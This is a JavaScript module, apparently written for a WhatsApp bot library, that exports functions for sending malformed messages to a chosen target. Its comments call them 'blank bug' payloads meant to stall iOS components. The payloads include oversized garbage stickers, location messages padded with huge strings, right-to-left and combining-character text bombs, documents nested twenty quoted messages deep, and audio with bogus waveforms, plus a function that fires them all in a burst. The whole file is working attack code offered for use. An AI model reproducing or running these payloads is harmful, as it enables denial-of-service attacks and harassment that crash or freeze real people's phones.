'use strict';
// bughard-blank-ios.js — iOS-targeted payloads for blank bugs
const _hex = n => Array.from({ length: n }, () => Math.floor(Math.random() * 16).toString(16)).join('');
const _rand = (a, b) => Math.floor(Math.random() * (b - a + 1)) + a;

// 1. sticker pack bomb — iOS sticker decoder allocation
async function iosStickerBomb(sock, target) {
  const sticker = Buffer.alloc(131072, 0x89);   // 128KB garbage sticker
  for (let i = 0; i < 6; i++) {
    await sock.sendMessage(target, {
      sticker,
      mimetype: 'image/webp'
    }).catch(() => {});
    await new Promise(r => setTimeout(r, _rand(60, 180)));
  }
}

// 2. location metadata flood — MapKit parser stall
async function iosLocationFlood(sock, target) {
  for (let i = 0; i < 8; i++) {
    await sock.relayMessage(target, {
      locationMessage: {
        degreesLatitude: 0.000 + i * 0.0001,
        degreesLongitude: 0.000 + i * 0.0001,
        name: 'L'.repeat(3000),
        address: 'A'.repeat(3000),
        url: 'https://maps.google.com/?q=' + 'x'.repeat(2000),
        jpegThumbnail: Buffer.alloc(16384, 0xff),
        contextInfo: {
          quotedMessage: { conversation: 'q'.repeat(2048) },
          expiration: 999999,
          ephemeralExpiration: 999999
        }
      }
    }, { messageId: 'IOS_LOC_' + Date.now() + '_' + i }).catch(() => {});
    await new Promise(r => setTimeout(r, _rand(80, 200)));
  }
}

// 3. RTL + emoji text bomb — CoreText layout stall
function _rtlBomb() {
  const rtlChars = '\u202E\u202F\u200F\u061C\u2067\u2069';
  const combining = '\u0300\u0301\u0302\u0303\u0304\u0305\u0306\u0307\u0308';
  const emojis = ['👨‍👩‍👧‍👦','🏴󠁧󠁢󠁳󠁣󠁴󠁿','👩🏽‍🚀','🧑🏾‍🤝‍🧑🏿'];
  let out = '';
  for (let i = 0; i < 400; i++) {
    out += rtlChars + emojis[i % emojis.length] + combining.repeat(5) + ' ';
  }
  return out.repeat(3);
}
async function iosRtlBomb(sock, target) {
  await sock.sendMessage(target, { text: _rtlBomb() }).catch(() => {});
}

// 4. document with nested caption — recursive renderer
async function iosDocNest(sock, target) {
  const nested = { conversation: 'x'.repeat(4096) };
  let wrap = nested;
  for (let i = 0; i < 20; i++) {
    wrap = { extendedTextMessage: { text: 'y'.repeat(200), contextInfo: { quotedMessage: wrap } } };
  }
  await sock.relayMessage(target, {
    documentMessage: {
      url: 'https://mmg.whatsapp.net/d/' + _hex(20),
      mimetype: 'application/pdf',
      title: 'd'.repeat(2000),
      pageCount: 9999,
      fileSha256: Buffer.alloc(32),
      fileLength: 0,
      mediaKey: Buffer.alloc(32),
      fileEncSha256: Buffer.alloc(32),
      directPath: '/v/t62.7118-24/',
      mediaKeyTimestamp: Math.floor(Date.now() / 1000),
      jpegThumbnail: Buffer.alloc(32768, 0xff),
      caption: 'c'.repeat(2000),
      contextInfo: { quotedMessage: wrap }
    }
  }, { messageId: 'IOS_DOC_' + Date.now() }).catch(() => {});
}

// 5. audio waveform flood
async function iosWaveFlood(sock, target) {
  const waveforms = Array.from({ length: 500 }, () => _rand(0, 255));
  await sock.relayMessage(target, {
    audioMessage: {
      url: 'https://mmg.whatsapp.net/d/' + _hex(20),
      mimetype: 'audio/ogg; codecs=opus',
      fileSha256: Buffer.alloc(32),
      fileLength: 0,
      seconds: 99999,
      ptt: true,
      mediaKey: Buffer.alloc(32),
      fileEncSha256: Buffer.alloc(32),
      directPath: '/v/t62.7118-24/',
      mediaKeyTimestamp: Math.floor(Date.now() / 1000),
      waveform: Buffer.from(waveforms)
    }
  }, { messageId: 'IOS_WAVE_' + Date.now() }).catch(() => {});
}

// 6. mixed iOS burst
async function iosMixedBurst(sock, target) {
  await iosStickerBomb(sock, target);
  await iosLocationFlood(sock, target);
  await iosRtlBomb(sock, target);
  await iosDocNest(sock, target);
  await iosWaveFlood(sock, target);
}

module.exports = {
  iosStickerBomb, iosLocationFlood, iosRtlBomb, iosDocNest, iosWaveFlood, iosMixedBurst
};
